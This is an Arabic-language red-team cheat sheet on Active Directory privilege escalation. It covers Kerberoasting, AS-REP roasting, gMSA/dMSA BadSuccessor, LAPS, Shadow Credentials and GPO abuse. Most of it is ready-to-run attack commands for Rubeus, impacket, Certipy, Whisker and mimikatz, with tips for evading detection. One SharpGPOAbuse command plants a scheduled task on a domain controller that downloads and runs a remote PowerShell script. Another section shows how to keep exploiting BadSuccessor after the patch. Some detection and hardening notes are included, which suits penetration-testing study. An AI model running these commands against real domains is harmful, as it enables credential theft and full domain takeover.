# 🚀 Active Directory – Privilege Escalation

> 📝 نوتة تصعيد الصلاحيات في Active Directory: هجمات Kerberos roasting، استغلال حسابات الخدمة المُدارة (gMSA / dMSA)، LAPS، Shadow Credentials، واستغلال الـ GPO عن طريق الـ Sites والـ WMI Filters و GPOddity. كل تقنية معاها شرح بالعربي، الأوامر، الأدوات (بادج GitHub)، وتقييم OPSEC.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / SIEM) |

---

# 1️⃣ Kerberoasting

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)
[![GitHub](https://img.shields.io/badge/GitHub-nidem%2Fkerberoast-181717?logo=github)](https://github.com/nidem/kerberoast)

## الفكرة

أي يوزر في الدومين يقدر يطلب **Service Ticket (TGS)** لأي خدمة ليها **SPN**. الجزء بتاع الخدمة في الـ TGS **بيتشفّر بالـ NTLM hash بتاع حساب الخدمة**. يعني تقدر تطلب تذكرة لحساب خدمة، تطلّعها، وتكسر الـ hash **offline** عشان تجيب باسورد الحساب الصريح. حسابات الخدمة غالبًا باسووردها قديمة وضعيفة وصلاحياتها عالية ← مكسب كبير.

## 1.1 دوّر على حسابات الخدمة (SPN)

```powershell
# AD Module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# PowerView
Get-DomainUser -SPN | select samaccountname, serviceprincipalname
Get-NetUser -SPN
```

📌 **الشرح:** بندوّر على حسابات اليوزرز اللي ليها `ServicePrincipalName` متسجّل — دي الـ Kerberoastable accounts.

## 1.2 اطلب الـ hash — Rubeus

```text
# إحصائيات بس (أنهي accounts وأنهي encryption)
Rubeus.exe kerberoast /stats

# حساب معيّن
Rubeus.exe kerberoast /user:svcadmin /simple

# OPSEC: بس الحسابات اللي بتدعم RC4 (عشان ما تعملش encryption downgrade يكشفه MDI)
Rubeus.exe kerberoast /stats /rc4opsec
Rubeus.exe kerberoast /user:svcadmin /simple /rc4opsec

# كله لملف
Rubeus.exe kerberoast /rc4opsec /outfile:hashes.txt

# عن طريق Loader (in-memory)
Loader.exe -path Rubeus.exe -args kerberoast /user:USERNAME /simple /rc4opsec /outfile:hashes.txt
```

🕵️ **OPSEC:** 🟡 لو طلبت تذكرة بـ **RC4 (0x17)** لحساب بيدعم AES = **encryption downgrade**، و MDI بيكشفه. استخدم `/rc4opsec` اللي بيستهدف بس الحسابات اللي **أصلًا** مش بتدعم AES ← مفيش downgrade.

## 1.3 طرق تانية لطلب الـ hash

```powershell
# Native .NET (من غير أدوات)
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/msp-sqlreport.msp.local"

# mimikatz — يصدّر التذاكر من الذاكرة
Invoke-Mimikatz -Command '"kerberos::list /export"'
klist
```

```bash
# impacket من Linux
GetUserSPNs.py wargrey.mon/grey:'digi@123' -dc-ip 192.168.1.50 -request
```

## 1.4 اكسر الـ hash offline

```powershell
# hashcat (mode 13100 لـ TGS-REP)
hashcat.exe -m 13100 hashes.txt rockyou.txt

# John
john --wordlist=words.txt hashgrey.txt
```

📌 **mode 13100** هو الـ Kerberoast (TGS-REP). لو الحساب AES هيبقى 19600/19700 وأصعب بكتير في الكسر.

> 💡 **AS-requested Service Tickets:** فيه طريقة أحدث لطلب TGS من غير ما تحتاج TGT صالح — اقرا بحث Semperis في المراجع.

🛡️ **الكشف والحماية (من الكورس):**
- **Event 4769** (طلب TGS) مع فلترة: Service Name مش `krbtgt` ومش بينتهي بـ `$` (مش حساب جهاز)، Account Name مش `machine@domain`، والـ **Ticket Encryption Type = `0x17`** (RC4). كتير من الطلبات دي من يوزر واحد في وقت قصير = Kerberoast.
- **الحماية:** باسوردات حسابات الخدمة **أطول من 35 حرف** وعشوائية، أو استخدم **gMSA** (باسورد 240 byte بيتغيّر لوحده)، وفعّل AES فقط على الحسابات.

---

# 2️⃣ AS-REP Roasting

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-HarmJ0y%2FASREPRoast-181717?logo=github)](https://github.com/HarmJ0y/ASREPRoast)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

## الفكرة

عادي الـ Kerberos بيطلب **Pre-Authentication**: اليوزر بيشفّر timestamp بالـ hash بتاعه ويبعته، والـ DC بيتأكد قبل ما يرجّع الـ TGT. **لو يوزر عنده خاصية "Do not require Kerberos preauthentication" مفعّلة**، أي حد يقدر يطلب AS-REP للحساب ده، والجزء المشفّر في الرد **بيتشفّر بالـ hash بتاع اليوزر** ← تكسره offline = باسورد اليوزر.

## 2.1 دوّر على الحسابات اللي Pre-Auth مقفول فيها

```powershell
# PowerView / AD Module
Get-DomainUser -PreauthNotRequired -Verbose
Get-NetUser -PreauthNotRequired
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}
```

```powershell
# PowerShell خام (DirectorySearcher) — UAC flag 4194304 = DONT_REQ_PREAUTH
$strFilter = "(&(objectCategory=User)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
$objDomain = New-Object System.DirectoryServices.DirectoryEntry
$objSearcher = New-Object System.DirectoryServices.DirectorySearcher
$objSearcher.SearchRoot = $objDomain
$objSearcher.Filter = $strFilter
$objSearcher.PropertiesToLoad.Add("name") | Out-Null
$objSearcher.FindAll() | Format-Table
```

## 2.2 اطلب الـ hash

```powershell
# ASREPRoast module
Get-ASREPHash -UserName VPN1user -Verbose
Invoke-ASREPRoast -Verbose
Invoke-ASREPRoast -Domain wargrey.mon -Server 192.168.1.50 | select -expand Hash

# Rubeus
Rubeus.exe asreproast /user:USERNAME /format:hashcat /nowrap /outfile:asrephashes.txt
```

```bash
# impacket من Linux (من غير credentials، بـ userlist)
GetNPUsers.py wargrey.mon/ -usersfile users.txt -dc-ip 192.168.1.50
```

## 2.3 التصعيد: اقفل Pre-Auth لحساب إنت متحكم فيه (Targeted)

```powershell
# لو معاك WriteProperty على اليوزر، فعّل الـ flag بالـ XOR بعدين ارجّعه
Set-DomainObject -Identity Control1User -XOR @{useraccountcontrol=4194304} -Verbose
Get-DomainUser -PreauthNotRequired -Verbose
```

📌 **ليه مفيد؟** لو لقيت ACL زي `WriteProperty` على يوزر معاه RDP مثلًا، تقدر تقفل الـ Pre-Auth بتاعه مؤقتًا، تكسر باسورده، وترجّع الـ flag زي ما كان.

## 2.4 اكسر الـ hash

```powershell
# hashcat (mode 18200 لـ AS-REP)
hashcat -m 18200 asrep.txt rockyou.txt

# John
john --wordlist=10k-worst-pass.txt asrephashes.txt
```

> 💡 **من PCAP:** لو معاك traffic متسجّل، `tshark -r file.pcap -T pdml > out.pdml` بعدين `krbpa2john.py` (من John Jumbo) بيطلّع الـ AS-REP hash.

🕵️ **OPSEC:** 🟡 طلب الـ AS-REP بيتسجّل (Event 4768). الـ targeted تعديل الـ UAC flag = تعديل ملحوظ، رجّعه بعد الكسر.

> 🧪 **سيناريو من GOAD (writeup: mayfly):** من Linux من غير أي credentials، بليستة يوزرز طلّعناها من الـ null session / الـ OSINT: `GetNPUsers.py north.sevenkingdoms.local/ -no-pass -usersfile users.txt -format hashcat` ← **`brandon.stark`** Pre-Auth مقفول عنده ← `$krb5asrep$23$brandon.stark@...` ← `hashcat -m 18200 hash.txt rockyou.txt` ← الباسورد ← أول domain user معانا.

---

# 3️⃣ gMSA (Group Managed Service Account)

[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)
[![GitHub](https://img.shields.io/badge/GitHub-micahvandeusen%2FgMSADumper-181717?logo=github)](https://github.com/micahvandeusen/gMSADumper)
[![GitHub](https://img.shields.io/badge/GitHub-rvazarkar%2FGMSAPasswordReader-181717?logo=github)](https://github.com/rvazarkar/GMSAPasswordReader)
[![GitHub](https://img.shields.io/badge/GitHub-Pennyw0rth%2FNetExec-181717?logo=github)](https://github.com/Pennyw0rth/NetExec)

## الفكرة

الـ **gMSA** حساب خدمة بيدير AD باسورده تلقائيًا (باسورد عشوائي 256 بايت بيتغيّر كل 30 يوم). ميزته الأمنية: **بس الـ principals المحددين في خاصية `PrincipalsAllowedToRetrieveManagedPassword` (أو `msDS-GroupMSAMembership`) يقدروا يقروا الباسورد** — حتى الأدمن مايقدرش من غير الصلاحية دي. بيحمي من Kerberoasting (الباسورد معقّد). **الاستغلال:** لو قدرت تتحكم في principal معاه صلاحية القراءة ← تقرا الـ blob وتحسب الـ NT hash وتعمل Pass-the-Hash.

```mermaid
flowchart LR
    A[اكتشف حسابات gMSA<br/>objectClass msDS-GroupManagedServiceAccount] --> B[مين يقدر يقرا الباسورد؟<br/>PrincipalsAllowedToRetrieveManagedPassword]
    B --> C[اخترق واحد من الـ principals دول]
    C --> D[اقرا msDS-ManagedPassword blob]
    D --> E[احسب NT hash بـ DSInternals]
    E --> F[Pass-the-Hash]
```

## 3.1 الاكتشاف

```powershell
# كل حسابات الـ gMSA
Get-ADServiceAccount -Filter *

# مين يقدر يقرا الباسورد
Get-ADServiceAccount -Identity gmsaDragon -Properties * | select PrincipalsAllowedToRetrieveManagedPassword
```

![PrincipalsAllowedToRetrieveManagedPassword](images/20.png)
*الخاصية بتبيّن إن جروب/جهاز معيّن (هنا `CN=BRAAVOS`) هو اللي مسموح له يقرا باسورد الـ gMSA — ده الهدف اللي لازم تتحكم فيه.*

## 3.2 اقرا الـ blob واحسب الـ hash

```powershell
# اقرا الـ blob (لازم تكون principal مسموح له)
$Passwordblob = (Get-ADServiceAccount -Identity gmsaDragon -Properties msDs-ManagedPassword).'msDS-ManagedPassword'
```

![قراءة الـ msDS-ManagedPassword blob](images/21.png)
*الـ blob بيترجع في صورة binary (MSDS-MANAGEDPASSWORD_BLOB) — مش قابل للقراءة مباشرةً، محتاج فكّ.*

```powershell
# فكّ الـ blob واحسب الـ NT hash بـ DSInternals
Import-Module C:\AD\Tools\DSInternals\DSInternals.psd1
$decodedpwd = ConvertFrom-ADManagedPasswordBlob $Passwordblob
ConvertTo-NTHash -Password $decodedpwd.SecureCurrentPassword
# أو احسب Kerberos keys
ConvertTo-KerberosKey -Password $decodedpwd.SecureCurrentPassword -Salt US.TECHCORP.LOCALhostjumpone.us.techcorp.local
```

![DSInternals – حساب الـ NT hash](images/22.png)
*`ConvertFrom-ADManagedPasswordBlob` فكّ الـ blob، و `ConvertTo-NTHash` طلّع الـ NT hash النهائي.*

## 3.3 Pass-the-Hash

```text
mimikatz # sekurlsa::pth /user:gmsaDragon /domain:essos.local /ntlm:<NTLM_HASH> /run:cmd.exe
```

![mimikatz sekurlsa::pth بالـ gMSA hash](images/23.png)
*الـ PTH نجح بالـ hash بتاع الـ gMSA — دلوقتي عندك session بصلاحيات حساب الخدمة.*

## 3.4 أدوات بديلة (Linux)

```bash
# NetExec
netexec ldap 10.10.10.10 -u user -p pass --gmsa
# gMSADumper
python3 gMSADumper.py -u User -p Password1 -d domain.local
# bloodyAD
bloodyAD --host 10.10.10.10 -d crash.lab -u john -p 'Pass123*' get search --filter '(ObjectClass=msDS-GroupManagedServiceAccount)' --attr msDS-ManagedPassword
# GMSAPasswordReader (Windows)
GMSAPasswordReader.exe --accountname SVC_SERVICE_ACCOUNT
```

🕵️ **ملاحظة:** لو معاك DA أصلًا تقدر تجيب الـ hash بـ DCSync — بس الاستغلال ده مفيد للـ **تصعيد** قبل ما توصل DA. (الـ **Golden gMSA** اللي بياخد الـ KDS root key موجود في نوتة الـ Persistence).

---

# 4️⃣ dMSA / BadSuccessor (CVE-2025)

[![GitHub](https://img.shields.io/badge/GitHub-logangoins%2FSharpSuccessor-181717?logo=github)](https://github.com/logangoins/SharpSuccessor)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## الفكرة

الـ **dMSA** (Delegated Managed Service Account) نوع أحدث من حسابات الخدمة في **Windows Server 2025**، بيقدر "يرث" صلاحيات حساب قديم عن طريق عملية **migration**. ثغرة **BadSuccessor** (اكتشفها Yuval Gordon – Akamai) بتستغل ده: لو معاك بس **CreateChild** على أي **OU**، تقدر تعمل dMSA وتعدّل خاصيتين فيه عشان **تنتحل أي يوزر في الدومين — حتى Domain Admin**.

| الخاصية | الدور |
|---|---|
| `msDS-GroupMSAMembership` | مين مسموح له يقرا باسورد الحساب |
| `msDS-ManagedAccountPrecededByLink` | أنهي حساب "اتبدل" بالـ dMSA ده (الهدف اللي بتنتحله) |

## 4.1 دوّر على OU معاها CreateChild

```powershell
# PowerView — مين معاه CreateChild على OU (مع استبعاد BUILTIN)
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs |
Where-Object {
    $_.ActiveDirectoryRights -match "CreateChild" -and
    $_.SecurityIdentifier -notmatch "S-1-5-32"
} | ForEach-Object {
    $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force; $_
} | Select-Object ObjectDN, IdentityName, ActiveDirectoryRights, ObjectAceType
```

## 4.2 اعمل dMSA موجّه بـ SharpSuccessor

```text
SharpSuccessor.exe add /impersonate:DMSAManager /path:"OU=DMSAHolder,DC=us,DC=techcorp,DC=local" /account:studentuser1 /name:attacker_dMSA
```

📌 **الشرح:** `/impersonate` = اليوزر اللي عايز تنتحله (أدمن)، `/path` = الـ OU اللي معاك عليها CreateChild، `/account` = حسابك الحالي، `/name` = اسم الـ dMSA الجديد.

## 4.3 اطلب الـ TGT بـ Rubeus

```text
Rubeus.exe tgtdeleg /nowrap
Rubeus.exe asktgs /targetuser:attacker_dmsa$ /service:krbtgt/US.TECHCORP.LOCAL /opsec /dmsa /nowrap /ptt /ticket:doIFTDCCB...
```

## 4.4 بعد الباتش (12 أغسطس 2025)

📌 **لو لسه عايز تستغلها بعد الباتش** لازم معاك صلاحية كتابة على الحساب المستهدف كمان عشان تظبط الخاصيتين الإضافيتين:

```powershell
Set-DomainObject -Identity DMSAManager -Set @{'msDS-SupersededManagedAccountLink'='CN=attacker_dMSA,OU=DMSAHolder,DC=us,DC=techcorp,DC=local'} -Verbose
Set-DomainObject -Identity DMSAManager -Set @{'msDS-SupersededServiceAccountState'=2} -Verbose
```

| الخاصية الجديدة اللي الباتش بيفحصها | معناها |
|---|---|
| `msDS-SupersededManagedAccountLink` | بيشاور على الـ dMSA اللي بدّله |
| `msDS-SupersededServiceAccountState` | حالة عملية الاستبدال |

🕵️ **الدفاع:** حدّث كل الـ DCs لـ **26100.4946+** على Server 2025. راجع مين معاه CreateChild على الـ OUs (KB5008383). 🔴 إنشاء dMSA وتعديل خصائصه ملحوظ لو فيه auditing.

---

# 5️⃣ LAPS (Local Administrator Password Solution)

[![GitHub](https://img.shields.io/badge/GitHub-Pennyw0rth%2FNetExec-181717?logo=github)](https://github.com/Pennyw0rth/NetExec)

## الفكرة

**LAPS** بيخزّن باسورد الـ **local Administrator** لكل جهاز في AD، وبيعشوّزه دوريًا. الباسورد متخزّن **clear text** في خاصية على object الجهاز، وبس اليوزرز اللي معاهم صلاحية صريحة يقدروا يقروه. **الاستغلال:** لو لقيت يوزر/جروب معاه صلاحية قراءة باسوردات LAPS لأجهزة ← تقرا باسورد الأدمن المحلي وتدخل.

## أنواع LAPS

| النوع | الخصائص |
|---|---|
| **Legacy LAPS** | `ms-Mcs-AdmPwd` (clear), `ms-Mcs-AdmPwdExpirationTime` |
| **Windows LAPS** (من أبريل 2023) | `msLAPS-Password`, `msLAPS-EncryptedPassword`, `msLAPS-EncryptedPasswordHistory`, `msLAPS-EncryptedDSRMPassword` |

## 5.1 الاكتشاف

```powershell
# أجهزة عليها LAPS
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*)(ms-Mcs-AdmPwd=*))' | select cn

# OUs اللي فيها أجهزة معمول عليها LAPS
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | ?{($_.ObjectAceType -like 'ms-LAPS-Password') -and ($_.ActiveDirectoryRights -match 'ReadProperty')}

# مين يقدر يقرا الباسوردات clear text
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | ?{($_.ObjectAceType -like 'ms-LAPS-Password') -and ($_.ActiveDirectoryRights -match 'ReadProperty')} | %{$_ | Add-Member NoteProperty 'IdentityName' (ConvertFrom-SID $_.SecurityIdentifier); $_} | select IdentityName
```

## 5.2 اقرا الباسورد

```powershell
# Windows LAPS module
Get-LapsADPassword -Identity us-mailmgmt -AsPlainText

# Legacy LAPS module
Import-Module AdmPwd.PS.psd1
Get-ADOrganizationalUnit -Filter * | ForEach-Object { Find-AdmPwdExtendedRights -Identity $_.DistinguishedName } | Format-List
```

```bash
# من Linux
crackmapexec ldap 192.168.56.12 -d essos.local -u jorah.mormont -p 'H0nnor!' --module laps
```

## 5.3 ادخل بالباسورد

```text
WSMan-WinRM.exe us-mailmgmt "set computername" .\administrator <LAPS-password>
```

🕵️ **OPSEC:** 🟡 قراءة خاصية LAPS بتتسجّل لو فيه auditing على الخاصية. 🔴 الدخول كـ local admin ممكن يتكشف.

---

# 6️⃣ Shadow Credentials (msDS-KeyCredentialLink)

[![GitHub](https://img.shields.io/badge/GitHub-eladshamir%2FWhisker-181717?logo=github)](https://github.com/eladshamir/Whisker)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## الفكرة

خاصية **`msDS-KeyCredentialLink`** بتخزّن مفاتيح عامة للـ **Passwordless / WHfB**. لو معاك **GenericWrite / GenericAll** على يوزر أو جهاز، تحقن public key بتاعك في الخاصية دي ← بعدها تعمل authentication كـ **PKINIT** باسم الهدف وتطلّع الـ NT hash بتاعه كمان، من غير ما تعرف باسورده.

```mermaid
flowchart LR
    A[GenericWrite/GenericAll<br/>على الهدف] --> B[احقن public key في<br/>msDS-KeyCredentialLink]
    B --> C[اطلب TGT بالشهادة<br/>PKINIT / asktgt]
    C --> D[getcredentials ← NT hash]
    D --> E[PTH / s4u]
```

## المتطلبات
- **AD CS** (أو Key Trust لو مفيش ADCS).
- دعم **PKINIT** و على الأقل DC واحد Server 2016+.
- **GenericWrite / GenericAll** على object الهدف (أو عضوية Key Admins / Enterprise Key Admins).

## 6.1 Windows (Whisker + Rubeus)

```powershell
# اتأكد من الصلاحية
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "StudentUsers"}

# ضيف الـ Shadow Credential
Whisker.exe add /target:supportXuser

# اطلب TGT بالشهادة واطلّع الـ hash
Rubeus.exe asktgt /user:supportXuser /certificate:MIIJuAIB... /password:"1OT0qA..." /domain:us.techcorp.local /dc:US-DC.us.techcorp.local /getcredentials /show /nowrap
```

## 6.2 استهداف جهاز (Computer Object) + S4U

```powershell
Whisker.exe add /target:us-helpdesk$
Rubeus.exe asktgt /user:us-helpdesk$ /certificate:MIIJ0A... /password:"ViGFoZ..." /domain:us.techcorp.local /dc:US-DC.us.techcorp.local /getcredentials /show
# انتحل أدمن على الجهاز
Rubeus.exe s4u /dc:us-dc.us.techcorp.local /ticket:doIGkD... /impersonateuser:administrator /ptt /self /altservice:cifs/us-helpdesk
```

## 6.3 Linux (Certipy)

```bash
certipy shadow auto -u khal.drogo@essos.local -p 'horse' -account 'viserys.targaryen'
certipy shadow auto -u viserys.targaryen@essos.local -hashes 'd96a55df...' -account 'jorah.mormont'
```

📌 **سلسلة ACL:** لو `khal` معاه GenericWrite على `viserys`، و`viserys` معاه GenericWrite على `jorah` ← تقدر تقفز بينهم بالـ Shadow Credentials خطوة بخطوة.

🕵️ **OPSEC:** 🟡 تعديل `msDS-KeyCredentialLink` بيتسجّل (Event 5136). نضيفة لأنها بتستخدم PKINIT شرعي.

# 7️⃣ GPO Abuse عن طريق AD Sites

[![GitHub](https://img.shields.io/badge/GitHub-FSecureLABS%2FSharpGPOAbuse-181717?logo=github)](https://github.com/FSecureLABS/SharpGPOAbuse)

## الفكرة

الـ **AD Site** تمثيل منطقي للشبكة الفيزيائية (subnets + DCs + replication). تقدر **تربط GPO بـ Site** كامل. لو لقيت **GenericWrite على GPO مربوط بـ Site فيه DC** ← تعدّل الـ GPO تضيف scheduled task تشتغل على الـ DC وتدّيك DCSync.

## 7.1 الاكتشاف

```powershell
# الـ Sites و الـ GPOs المربوطة بيها
Import-Module ActiveDirectory.psd1
Get-ADReplicationSite -Server eu.local
Get-ADReplicationSite -Server eu.local -Properties gpLink

# الـ subnet والأجهزة فيه
Get-ADReplicationSubnet -Server eu.local -Filter *
Get-ADComputer -Server eu.local -Filter * -Properties IPv4Address | ?{$_.IPv4Address -like "192.168.12.*"} | select Name, IPv4Address

# ACLs مهمة على الـ GPO
Find-InterestingDomainAcl -Domain eu.local -SearchBase "CN={GUID},CN=Policies,CN=System,DC=eu,DC=local" -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'storagesvc'}
```

## 7.2 الاستغلال — SharpGPOAbuse

```text
SharpGPOAbuse.exe --AddComputerTask --TaskName 'Svc' --Author techsys\admin --Command "cmd.exe" --Arguments "/c powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://192.168.100.10/adddcsync.ps1'))\"" --GPOName TECHSYS-DC-SITE --Domain techsys.corp --DomainController sys-dc.techsys.corp --Force
```

📌 **بعد كده:** استنى الـ `gpupdate` على الـ DC (أو أجبره)، السكربت هيدّي الـ `storagesvc` صلاحية DCSync، وبعدها:

```powershell
# اطلب تذكرة جديدة واعمل DCSync
Get-ADReplAccount -SamAccountName administrator -Server eu-dc.eu.local
```

🕵️ **OPSEC:** 🔴 تعديل GPO + scheduled task على DC = صاخب جدًا. الـ DCSync بيتكشف بـ MDI.

---

# 8️⃣ WMI Filters Abuse

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

## الفكرة

الـ **WMI Filter** بيتربط بـ GPO عشان يحدّد أنهي أجهزة الـ GPO يتطبّق عليها (شرط WMI). لو معاك **WriteProperty على الـ WMI Filter**، تقدر **تعدّل الشرط** عشان توسّع (أو تضيّق) الأجهزة اللي الـ GPO بتتطبّق عليها ← توجّه سياسة لأجهزة مكانتش مقصودة.

```mermaid
flowchart LR
    A[WriteProperty على WMI Filter] --> B[عدّل شرط الـ WQL]
    B --> C[GPO تتطبّق على أجهزة جديدة<br/>حسب الشرط اللي إنت كتبته]
    C --> D[تنفيذ/تصعيد على الأجهزة دي]
```

![WMI Filter Abuse — توجيه الـ GPO لأجهزة جديدة](images/wmi-filter-abuse.svg)
*بتعديل شرط الـ WQL في الفلتر، إنت اللي بتقرّر أنهي أجهزة تتحقّق الشرط ← فالـ GPO (اللي ممكن تضيف يوزرك لـ local admins) بتتطبّق على الأجهزة اللي إنت اخترتها.*

## 8.1 الاكتشاف

```powershell
# أنهي GPO مستخدمة WMI filter
(Get-DomainObject -SearchBase "CN=Policies,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=groupPolicyContainer)" | ?{$_.gpcwqlfilter -ne $null}).Displayname

# مين معاه modify على الـ WMI filter
Get-DomainObjectAcl -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" | ?{$_.ActiveDirectoryRights -like "*WriteProperty*"} | %{ConvertFrom-SID $_.SecurityIdentifier}

# محتوى الـ WMI filter
Get-DomainObject -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" -Properties name,mswmi-name,mswmi-parm2 | fl
```

## 8.2 التعديل

```powershell
# عدّل شرط الـ WQL بتاع الفلتر (مثال: GPO تتطبّق لما يظهر Event 4625 فيه نص معيّن)
Set-DomainObject -Identity "{GPO-GUID}" -Set @{ 'mswmi-parm2' = "1;3;10;120;WQL;root\CIMv2;SELECT EventCode FROM Win32_NTLogEvent WHERE Logfile='Security' AND EventCode=4625 AND Message LIKE '%LetMeAdConnectIn%';" } -Verbose
```

📌 **الشرح:** الـ `mswmi-parm2` هو شرط الـ WQL. بتعديله، الـ GPO (اللي ممكن تضيف يوزرك لجروب admins محلي) هتتطبّق على أي جهاز بيحقّق الشرط اللي إنت كتبته.

🕵️ **OPSEC:** 🟡 تعديل WMI filter غير شائع فممكن يلفت نظر. راقب تعديلات objects الـ `msWMI-Som`.

---

# 9️⃣ GPO Abuse – GPOddity (NTLM Relay + gPCFileSysPath)

[![GitHub](https://img.shields.io/badge/GitHub-synacktiv%2FGPOddity-181717?logo=github)](https://github.com/synacktiv/GPOddity)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

## الفكرة

كل GPO ليها جزئين: **GPC** (object في LDAP فيه الإعدادات العامة وخاصية `gPCFileSysPath`) و **GPT** (الملفات الفعلية في SYSVOL: scripts، scheduled tasks، إلخ). الأجهزة بتقرا `gPCFileSysPath` عشان تعرف تجيب الـ GPT منين.

**GPOddity:** لو معاك صلاحية كتابة على الـ **GPC بس** (في LDAP) — مثلًا عن طريق **NTLM relay** لحساب عنده **WriteDACL** على الـ GPO — بتغيّر `gPCFileSysPath` يشاور على **SMB share بتاعك** فيه GPT خبيث (scheduled task). الأجهزة المربوطة بالـ GPO بتسحب الـ policy من عندك وتنفّذها كـ **SYSTEM**. ميزتها: **مش محتاج تكتب في SYSVOL** خالص.

🕵️ **OPSEC:** 🔴 تعديل `gPCFileSysPath` لـ مسار برّه SYSVOL شاذ جدًا (Event 5136 على الـ GPC)، والـ NTLM relay بيتكشف بـ MDI. ⚠️ **رجّع** `gPCFileSysPath` للقيمة الأصلية بعد الاستغلال (GPOddity بيعمل كده لما تقفله بـ Ctrl+C).

🛡️ **الحماية:** **LDAP Signing + Channel Binding** (بتمنع الـ relay لـ LDAP/LDAPS)، شيل WriteDACL من على الـ GPOs لغير الـ Tier-0، و SMB signing.

## 9.1 تعديل مباشر للـ GPO (GenericAll) — مثال AppLocker

لو معاك **GenericAll / GenericWrite** على الـ GPO نفسها (مش محتاج relay)، تقدر تعدّلها بالـ **GPMC** عادي:

🕵️ **OPSEC:** 🔴 الكورس نفسه بيقول إن تعديل الـ GPO **مش OPSEC safe**، بس لسه threat actors بيستخدموه كتير. أي تعديل بيغيّر رقم الـ version وبيتسجّل (Event 5136).

---

# 📚 المراجع

- [HackTricks – Kerberoast](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberoast.html)
- [HackTricks – ASREPRoast](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/asreproast.html)
- [The Hacker Recipes – Kerberoasting](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast)
- [The Hacker Recipes – ASREProasting](https://www.thehacker.recipes/ad/movement/kerberos/asreproast)
- [harmj0y – Roasting AS-REPs](https://blog.harmj0y.net/activedirectory/roasting-as-reps/)
- [XPN – Kerberos Attacks Part 1](https://blog.xpnsec.com/kerberos-attacks-part-1/) · [Part 2](https://blog.xpnsec.com/kerberos-attacks-part-2/)
- [Semperis – AS-requested Service Tickets](https://www.semperis.com/blog/new-attack-paths-as-requested-sts/)
- [Akamai – Abusing dMSA (BadSuccessor)](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [The Hacker Recipes – gMSA / GoldenGMSA](https://www.thehacker.recipes/ad/movement/dacl/read-gmsa-password)
- [SpecterOps – Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)
- [IFCR – Certipy 2.0 (Shadow Credentials / Golden Certificates)](https://research.ifcr.dk/certipy-2-0-bloodhound-new-escalations-shadow-credentials-golden-certificates-and-more-34d1c26f0dc6)
- [GitHub – jwardsmith/Active-Directory-Exploitation](https://github.com/jwardsmith/Active-Directory-Exploitation)

